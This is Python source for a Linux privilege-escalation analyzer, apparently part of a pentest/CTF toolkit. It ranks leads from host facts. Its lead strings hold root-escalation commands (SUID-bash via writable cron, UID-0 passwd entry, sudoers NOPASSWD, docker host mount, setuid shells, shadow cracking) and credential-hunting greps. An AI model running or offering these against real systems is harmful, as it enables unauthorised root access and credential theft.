"""Turn collected facts into findings and a ranked "Where to start" list.

Every weight lives in SCORES, the same idea as recon/leads.py: modules report a
lead *kind* and this table decides how promising it is, so the ranking is
deterministic and easy to argue about in a pull request. We reuse recon's
`Lead`, `Finding` and `leads.rank`; only the score table is privesc's own.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field

from soul_toolkit.core.models import Finding, Lead
from soul_toolkit.privesc import gtfobins
from soul_toolkit.privesc.parse import Facts
from soul_toolkit.recon import leads as leads_mod

# Higher = try it sooner. Roughly: a direct root shell > write a file root reads/runs
# > a known-good local technique > credentials to reuse > version checks to confirm.
SCORES: dict[str, int] = {
    "sudo-all": 100,            # sudo ALL, or NOPASSWD: ALL
    "writable-passwd": 98,      # /etc/passwd writable -> add a root user
    "sudo-gtfo": 96,            # sudo a binary with a known shell escape
    "writable-sudoers": 95,     # /etc/sudoers(.d) writable
    "cron-writable": 94,        # a script a root cron job runs is writable by us
    "docker-group": 93,         # docker group = root via a container mount
    "writable-unit": 92,        # a systemd unit file is writable
    "lxd-group": 91,            # lxd/lxc group = root via a privileged container
    "caps-setuid": 90,          # cap_setuid/setgid on a shell-capable binary
    "suid-gtfo": 88,            # SUID binary with a known shell escape
    "shadow-readable": 86,      # /etc/shadow readable -> crack hashes offline
    "nfs-norootsquash": 82,     # exported share with no_root_squash
    "pwnkit": 78,               # pkexec present (CVE-2021-4034) - confirm the version
    "sudo-baron-samedit": 76,   # sudo in the CVE-2021-3156 range - confirm the version
    "disk-group": 72,           # disk group = raw read of the filesystem
    "sudo-other": 70,           # a sudo entry we can't map to a known escape
    "ssh-key": 60,              # a readable private key to reuse
    "sgid-gtfo": 58,            # SGID binary with a shell escape (group, not root)
    "shadow-group": 56,         # shadow group = read the hashes
    "writable-ldso": 55,        # ld.so.conf(.d) writable -> library hijack
    "creds-config": 52,         # config files we can read that mention a password
    "suid-unknown": 48,         # a non-standard SUID binary worth a look
    "history": 44,              # shell history that may hold passwords
    "adm-group": 40,            # adm group = read the logs
    "kernel-dirtypipe": 38,     # kernel in the Dirty Pipe range - confirm, then exploit
    "kernel-dirtycow": 35,      # old kernel: Dirty COW
    "root-procs": 20,           # things running as root (watch for a hidden cron)
}


def score_for(kind: str) -> int:
    try:
        return SCORES[kind]
    except KeyError:  # pragma: no cover - guards against a typo in a new check
        raise ValueError(f"unknown privesc lead kind {kind!r}; add it to SCORES") from None


@dataclass
class PrivescResult:
    facts: Facts
    findings: list[Finding] = field(default_factory=list)
    leads: list[Lead] = field(default_factory=list)
    checked_clean: list[str] = field(default_factory=list)  # checks that found nothing


class _Collector:
    def __init__(self) -> None:
        self.findings: list[Finding] = []
        self.leads: list[Lead] = []

    def finding(self, module: str, title: str, severity: str = "info", detail: str = "", data=None) -> None:
        self.findings.append(Finding(module, 0, title, severity, detail, data or {}))

    def lead(self, kind: str, title: str, why: str, command: str = "") -> None:
        self.leads.append(Lead(kind, 0, title, why, command, score_for(kind)))


# --------------------------------------------------------------------------- sudo

_SUDO_ALL = re.compile(r"\(ALL(\s*:\s*ALL)?\)\s+(NOPASSWD:\s*)?ALL\b")
_SUDO_ENTRY = re.compile(r"^\s*\(([^)]*)\)\s+(.*)$")
_SUDO_TAGS = ("NOPASSWD:", "PASSWD:", "SETENV:", "NOSETENV:", "NOEXEC:", "EXEC:")


def _sudo_commands(lines: list[str]) -> list[tuple[str, bool, bool]]:
    """(binary_path, nopasswd, constrained) for each command the user may run.

    *constrained* means the entry fixes arguments after the binary (e.g.
    `systemctl restart apache2`), so a generic GTFOBins shell escape usually
    does not apply - you can't change the arguments.
    """
    out: list[tuple[str, bool, bool]] = []
    for line in lines:
        m = _SUDO_ENTRY.match(line)
        spec = m.group(2) if m else (line.strip() if line.strip().startswith("/") else "")
        if not spec:
            continue
        nopass = "NOPASSWD:" in spec
        for tag in _SUDO_TAGS:
            spec = spec.replace(tag, " ")
        for command in spec.split(","):
            tokens = command.split()
            if not tokens or not tokens[0].startswith("/"):
                continue
            args = tokens[1:]
            # A lone binary, or one whose only "argument" is a wildcard, is unconstrained.
            constrained = bool(args) and args != ["*"]
            out.append((tokens[0], nopass, constrained))
    return out


def _check_sudo(f: Facts, c: _Collector) -> None:
    lines = f.lines("sudo")
    if not lines:
        return
    if _SUDO_ALL.search("\n".join(lines)):
        c.finding("sudo", "sudo: full root access", "high",
                  "This user may run any command as root via sudo.")
        c.lead("sudo-all", "sudo gives you a root shell",
                "This user can run anything as root.", "sudo -i")
        return

    seen: set[str] = set()
    for binary, nopass, constrained in _sudo_commands(lines):
        if binary in seen:
            continue
        seen.add(binary)
        base = gtfobins.basename(binary)
        prefix = "NOPASSWD " if nopass else ""
        gt = gtfobins.lookup(binary)
        if gt and gt.sudo and not constrained:
            c.finding("sudo", f"sudo: {prefix}{base}", "high",
                      f"You can run `{binary}` via sudo, and it has a known shell escape. "
                      f"{gt.note or ''}".strip(), {"url": gt.url})
            c.lead("sudo-gtfo", f"sudo {base} -> root shell",
                   f"{binary} can run other commands, so sudo makes it a root shell. See {gt.url}",
                   f"sudo {binary}")
        elif gt and gt.sudo and constrained:
            c.finding("sudo", f"sudo: {prefix}{base} (fixed arguments)", "medium",
                      f"You can run `{binary}` via sudo, but the arguments are fixed, so the usual "
                      f"{base} shell escape doesn't directly apply. Look for a $PATH hijack, a "
                      "config/file it reads that you control, or a wildcard.", {"url": gt.url})
            c.lead("sudo-other", f"sudo {base} (args fixed) - look closer",
                   f"sudo lets you run {binary} with fixed args; check for a PATH hijack or a file "
                   "it reads that you can write.", f"sudo {binary}")
        else:
            c.finding("sudo", f"sudo: {prefix}{base}", "medium",
                      f"You can run `{binary}` via sudo. No canned escape - check what it "
                      "reads, writes or executes, and whether you control its input.")
            c.lead("sudo-other", f"sudo {base} - look for a way in",
                   f"You can run {binary} as root; see if it reads a file you control, "
                   "writes somewhere useful, or runs a sub-command.", f"sudo {binary}")


# --------------------------------------------------------------------------- suid / sgid

def _check_suid(f: Facts, c: _Collector) -> None:
    unusual: list[str] = []
    for path in f.lines("suid"):
        base = gtfobins.basename(path)
        if base == "pkexec":
            c.finding("suid", "pkexec is SUID (PwnKit)", "medium",
                      "pkexec is present and SUID. Unpatched polkit is vulnerable to CVE-2021-4034 "
                      "(PwnKit), a reliable local root. Confirm the polkit version before relying on it.",
                      {"url": "https://github.com/ly4k/PwnKit"})
            c.lead("pwnkit", "PwnKit (CVE-2021-4034) via pkexec",
                   "pkexec is SUID; unpatched polkit gives instant root. Check the version first.",
                   "pkexec --version")
            continue
        if base in gtfobins.COMMON_SUID:
            continue
        gt = gtfobins.lookup(path)
        if gt and gt.suid:
            c.finding("suid", f"SUID: {base}", "high",
                      f"`{path}` is SUID-root and has a known shell escape. {gt.note or ''}".strip(),
                      {"url": gt.url})
            c.lead("suid-gtfo", f"SUID {base} -> root shell",
                   f"{path} runs as root because it's SUID, and it can spawn a shell. See {gt.url}",
                   f"{path}  # see GTFOBins for the exact SUID invocation")
        else:
            unusual.append(path)
    if unusual:
        c.finding("suid", "Unusual SUID binaries", "low",
                  "These SUID-root files aren't standard. A custom or old one may be the intended "
                  "route - check versions and what each one does.",
                  {"lines": unusual})
        for path in unusual[:5]:
            c.lead("suid-unknown", f"Look at SUID {gtfobins.basename(path)}",
                   f"{path} is SUID-root and not a standard binary; check its version and behaviour.",
                   f"ls -la {path}")


def _check_sgid(f: Facts, c: _Collector) -> None:
    for path in f.lines("sgid"):
        base = gtfobins.basename(path)
        if base in gtfobins.COMMON_SUID:
            continue
        gt = gtfobins.lookup(path)
        if gt and gt.suid:
            c.finding("sgid", f"SGID: {base}", "low",
                      f"`{path}` is SGID and has a shell escape - this gets you the file's *group*, "
                      "not root, but a privileged group (shadow, disk) can still matter.",
                      {"url": gt.url})
            c.lead("sgid-gtfo", f"SGID {base} -> group shell",
                   f"{path} runs as its group; useful if that group is privileged. See {gt.url}",
                   f"{path}")


# --------------------------------------------------------------------------- capabilities

_CAP_SHELL = ("cap_setuid", "cap_setgid")
_CAP_READ = ("cap_dac_override", "cap_dac_read_search")


def _check_caps(f: Facts, c: _Collector) -> None:
    for line in f.lines("caps"):
        if line.startswith("##"):
            continue
        path = line.split()[0] if line.split() else ""
        low = line.lower()
        base = gtfobins.basename(path)
        if any(cap in low for cap in _CAP_SHELL):
            sev = "high" if gtfobins.lookup(path) else "medium"
            c.finding("caps", f"Capability: {base} has {_named_cap(low, _CAP_SHELL)}", sev,
                      f"`{line.strip()}` - cap_setuid lets this binary set its UID to 0. On a "
                      "scripting binary (python, perl, ruby) that's a direct root shell.")
            c.lead("caps-setuid", f"{base} has cap_setuid -> root",
                   f"{path} can set its UID to 0 via file capabilities.",
                   _cap_hint(base, path))
        elif any(cap in low for cap in _CAP_READ):
            c.finding("caps", f"Capability: {base} has {_named_cap(low, _CAP_READ)}", "medium",
                      f"`{line.strip()}` - this bypasses file read (or read/write) permissions, so "
                      "you can read /etc/shadow or other protected files.")


def _named_cap(low: str, caps: tuple[str, ...]) -> str:
    return next((cap for cap in caps if cap in low), "a capability")


def _cap_hint(base: str, path: str) -> str:
    if base.startswith("python"):
        return f"{path} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'"
    if base == "perl":
        return f"{path} -e 'use POSIX; POSIX::setuid(0); exec \"/bin/sh\";'"
    return f"{path}  # set UID to 0, then exec a shell"


# --------------------------------------------------------------------------- cron

def _check_cron(f: Facts, c: _Collector) -> None:
    writable = [p for p in f.marked("cron_scripts") + f.marked("cron_files") if p.writable]
    for p in writable:
        c.finding("cron", f"Writable cron script: {p.path}", "high",
                  f"`{p.path}` runs from cron (often as root) and you can write to it. Append a "
                  "reverse shell or a SUID-bash line and wait for the next run.")
        c.lead("cron-writable", f"Edit {p.path} (runs from cron)",
               "A script a root cron job runs is writable by you; what you add runs as root.",
               f"echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> {p.path}")
    # Surface the crontab so the report shows what runs, even when nothing is writable.
    crontab = f.lines("cron_crontab")
    if crontab:
        c.finding("cron", "Root crontab", "info",
                  "Scheduled jobs. Look for scripts in writable paths, wildcards (tar/rsync "
                  "injection), or a PATH set to somewhere you can write.", {"lines": crontab})


# --------------------------------------------------------------------------- critical files

def _check_critical(f: Facts, c: _Collector) -> None:
    for p in f.marked("critical"):
        name = p.path
        if name == "/etc/passwd" and p.writable:
            c.finding("files", "/etc/passwd is writable", "high",
                      "You can add a root-UID account with a known password.")
            c.lead("writable-passwd", "Add a root user to /etc/passwd",
                   "/etc/passwd is writable, so you can append a UID-0 account you control.",
                   "openssl passwd -1 -salt x pass  # then add  root2:HASH:0:0::/root:/bin/bash")
        elif name == "/etc/shadow" and p.readable:
            c.finding("files", "/etc/shadow is readable", "high",
                      "You can read the password hashes and crack them offline with john/hashcat.")
            c.lead("shadow-readable", "Crack hashes from /etc/shadow",
                   "/etc/shadow is readable; unshadow it and run john.",
                   "cat /etc/shadow  # then: unshadow passwd shadow > h; john h")
        elif name in ("/etc/sudoers",) and p.writable:
            c.finding("files", "/etc/sudoers is writable", "high",
                      "Grant yourself NOPASSWD: ALL.")
            c.lead("writable-sudoers", "Give yourself sudo in /etc/sudoers",
                   "/etc/sudoers is writable.",
                   f"echo '{f.user} ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers")
        elif name == "/etc/sudoers.d" and p.writable:
            c.finding("files", "/etc/sudoers.d is writable", "high",
                      "Drop a sudoers file granting yourself NOPASSWD: ALL.")
            c.lead("writable-sudoers", "Drop a file in /etc/sudoers.d",
                   "/etc/sudoers.d is writable.",
                   f"echo '{f.user} ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/x")
        elif name in ("/etc/ld.so.conf", "/etc/ld.so.conf.d") and p.writable:
            c.finding("files", f"{name} is writable", "medium",
                      "You can add a library search path and hijack a library a privileged binary loads.")
            c.lead("writable-ldso", f"Library hijack via {name}",
                   f"{name} is writable; point the loader at a directory you control.")


def _check_units(f: Facts, c: _Collector) -> None:
    for path in f.lines("writable_units"):
        c.finding("systemd", f"Writable unit: {path}", "high",
                  f"`{path}` is a systemd unit you can edit. Set ExecStart to your payload; it runs "
                  "as the unit's User (often root) on start or on its timer.")
        c.lead("writable-unit", f"Hijack {gtfobins.basename(path)}",
               "A systemd unit file is writable; what you put in ExecStart runs as its User.",
               f"# edit ExecStart= in {path}, then: systemctl daemon-reload && systemctl start ...")


def _check_exports(f: Facts, c: _Collector) -> None:
    for line in f.lines("exports"):
        if line.strip().startswith("#"):
            continue
        if "no_root_squash" in line:
            share = line.split()[0] if line.split() else "the share"
            c.finding("nfs", "NFS export with no_root_squash", "high",
                      f"`{line.strip()}` - mount it from a box where you're root, drop a SUID binary "
                      "in it, and run that SUID binary here.", {"url": "https://gtfobins.github.io/"})
            c.lead("nfs-norootsquash", f"Mount {share} and plant a SUID binary",
                   "no_root_squash means root on the client is root on the share.",
                   f"# on your box:  mount -t nfs {f.hostname or '<ip>'}:{share} /mnt")


# --------------------------------------------------------------------------- groups

_GROUP_CHECKS = {
    "docker": ("docker-group", "high", "docker",
               "Members of the docker group can mount the host filesystem as root inside a container.",
               "docker run -v /:/mnt --rm -it alpine chroot /mnt sh"),
    "lxd": ("lxd-group", "high", "lxd",
            "The lxd/lxc group can launch a privileged container that mounts the host as root.",
            "# lxd init; import an alpine image; launch with security.privileged, mount / "),
    "lxc": ("lxd-group", "high", "lxc", "The lxc group can launch a privileged container.",
            "# see the lxd privesc technique"),
    "disk": ("disk-group", "medium", "disk",
             "The disk group can read the raw filesystem device, so you can read any file (debugfs).",
             "debugfs /dev/sda1  # then cat /etc/shadow"),
    "shadow": ("shadow-group", "medium", "shadow",
               "The shadow group can read /etc/shadow and crack the hashes.",
               "cat /etc/shadow"),
    "adm": ("adm-group", "low", "adm",
            "The adm group can read system logs, which sometimes hold credentials.",
            "grep -ri pass /var/log 2>/dev/null"),
}


def _check_groups(f: Facts, c: _Collector) -> None:
    groups = set(f.groups)
    for group, (kind, sev, _mod, why, cmd) in _GROUP_CHECKS.items():
        if group in groups:
            c.finding("groups", f"Member of the {group!r} group", sev, why, {})
            c.lead(kind, f"Abuse the {group} group", why, cmd)


# --------------------------------------------------------------------------- creds

def _check_creds(f: Facts, c: _Collector) -> None:
    keys = [p.path for p in f.marked("ssh_keys") if p.readable]
    if keys:
        c.finding("creds", "Readable SSH private keys", "medium",
                  "Private keys you can read. Try each against this host and others as its owner.",
                  {"lines": keys})
        c.lead("ssh-key", "Reuse a readable SSH private key",
               "A private key readable by you may log in as its owner here or elsewhere.",
               f"chmod 600 key; ssh -i key <user>@{f.hostname or 'target'}")
    configs = f.lines("configs")
    if configs:
        c.finding("creds", "Config files mentioning a password", "medium",
                  "Readable files that contain 'password'. Reused passwords are the most common "
                  "privesc on easy boxes - check each, then try `su` to other users.",
                  {"lines": configs})
        c.lead("creds-config", "Read configs for a reusable password",
               "Config files you can read mention a password; people reuse them for su/ssh.",
               f"grep -ri password {configs[0].rsplit('/', 1)[0] if configs else '/var/www'} 2>/dev/null")
    history = [p.path for p in f.marked("history") if p.readable]
    if history:
        c.finding("creds", "Readable shell history", "low",
                  "History files can hold passwords typed on the command line.", {"lines": history})
        c.lead("history", "Grep shell history for secrets",
               "Readable history may hold a password typed as an argument.",
               f"cat {history[0]}")


# --------------------------------------------------------------------------- system / versions

_VER = re.compile(r"(\d+)\.(\d+)(?:\.(\d+))?(?:p(\d+))?")


def _ver_tuple(text: str) -> tuple[int, ...]:
    m = _VER.search(text)
    if not m:
        return ()
    return tuple(int(g) for g in m.groups(default="0"))


def _check_system(f: Facts, c: _Collector) -> None:
    sudo_v = f.meta.get("sudo_version", "")
    v = _ver_tuple(sudo_v)
    # CVE-2021-3156 (Baron Samedit): sudo before 1.9.5p2, from 1.8.2. v is always
    # (major, minor, patch, p) because _ver_tuple fills missing groups with 0.
    baron = bool(v) and ((1, 8, 2) <= v[:3] < (1, 9, 5) or (v[:3] == (1, 9, 5) and v[3] < 2))
    if baron:
        c.finding("system", "sudo may be vulnerable to Baron Samedit (CVE-2021-3156)", "medium",
                  f"Reported sudo version: {sudo_v}. Versions 1.8.2-1.9.5p1 are affected by a heap "
                  "overflow that gives root. Many distros backported a fix, so confirm before relying on it.",
                  {"url": "https://github.com/blasty/CVE-2021-3156"})
        c.lead("sudo-baron-samedit", "Check sudo for Baron Samedit (CVE-2021-3156)",
               "The sudo version is in the vulnerable range; confirm with the check, then exploit.",
               "sudoedit -s / 2>&1 | head  # a 'malloc' crash means likely vulnerable")

    kernel = f.kernel
    kv = _ver_tuple(kernel)
    if kv[:2] and (5, 8) <= kv[:2] <= (5, 16):
        c.finding("system", "Kernel in the Dirty Pipe range (CVE-2022-0847)", "low",
                  f"Kernel {kernel}. 5.8 through 5.16.11 are affected by Dirty Pipe. Confirm the exact "
                  "patch level - distros fixed it in point releases.", {})
        c.lead("kernel-dirtypipe", "Check the kernel for Dirty Pipe (CVE-2022-0847)",
               f"Kernel {kernel} is in the Dirty Pipe range; confirm the exact build before exploiting.",
               "uname -r")
    elif kv[:3] and kv[:3] < (4, 8, 3):
        c.finding("system", "Old kernel - possibly Dirty COW (CVE-2016-5195)", "low",
                  f"Kernel {kernel} predates the Dirty COW fix.", {})
        c.lead("kernel-dirtycow", "Check the kernel for Dirty COW (CVE-2016-5195)",
               f"Kernel {kernel} predates the fix.", "uname -r")

    procs = f.lines("procs")
    if procs:
        c.finding("system", f"{len(procs)} process(es) running as root (snapshot)", "info",
                  "A single snapshot of root processes. Something custom here may be a cron/timer "
                  "job you can't see directly - worth watching with pspy.", {"lines": procs[:40]})


# --------------------------------------------------------------------------- driver

_CHECKS = [
    ("sudo rights", _check_sudo),
    ("SUID binaries", _check_suid),
    ("SGID binaries", _check_sgid),
    ("capabilities", _check_caps),
    ("cron jobs", _check_cron),
    ("critical file permissions", _check_critical),
    ("writable systemd units", _check_units),
    ("NFS exports", _check_exports),
    ("group memberships", _check_groups),
    ("credentials and keys", _check_creds),
    ("kernel and sudo versions", _check_system),
]


def analyze(facts: Facts) -> PrivescResult:
    result = PrivescResult(facts=facts)
    for label, check in _CHECKS:
        c = _Collector()
        check(facts, c)
        if not c.findings and not c.leads:
            result.checked_clean.append(label)
        result.findings.extend(c.findings)
        result.leads.extend(c.leads)
    result.leads = leads_mod.rank(result.leads)
    return result
